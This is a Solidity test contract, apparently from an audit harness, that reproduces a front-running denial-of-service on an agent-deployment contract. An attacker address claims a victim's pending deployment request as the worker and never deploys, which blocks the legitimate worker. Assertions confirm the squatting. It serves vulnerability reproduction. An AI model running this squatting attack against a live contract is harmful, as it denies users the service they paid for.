// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_213_L04_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xCAFE);
    address internal worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    bytes32 internal p1 = bytes32(uint256(1));
    bytes32 internal p2 = bytes32(uint256(2));
    bytes32 internal req1;
    bytes32 internal req2;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequests() private {
        vm.startPrank(victim);
        req1 = blueprint.createAgentWithToken(p1, "proposal1", address(0), "server", address(mockToken));
        req2 = blueprint.createAgentWithToken(p2, "proposal2", address(0), "server", address(mockToken));
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();
        _createRequests();

        // Before: legitimate worker picks up req1.
        vm.startPrank(worker);
        bool okBefore = _probe(
            "workerSubmit",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p1, req1)
        );
        vm.stopPrank();
        assertTrue(okBefore, "before probe failed");

        // Attack: attacker squats req2 as worker and never deploys.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(p2, req2);

        (, address deployWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorker, attacker, "attacker not assigned as worker");

        // After: legitimate worker cannot pick up the fresh squatted req2.
        vm.startPrank(worker);
        bool okAfter = _probe(
            "workerSubmit",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p2, req2)
        );
        vm.stopPrank();
        assertFalse(okAfter, "after probe succeeded - no DoS");
    }
}
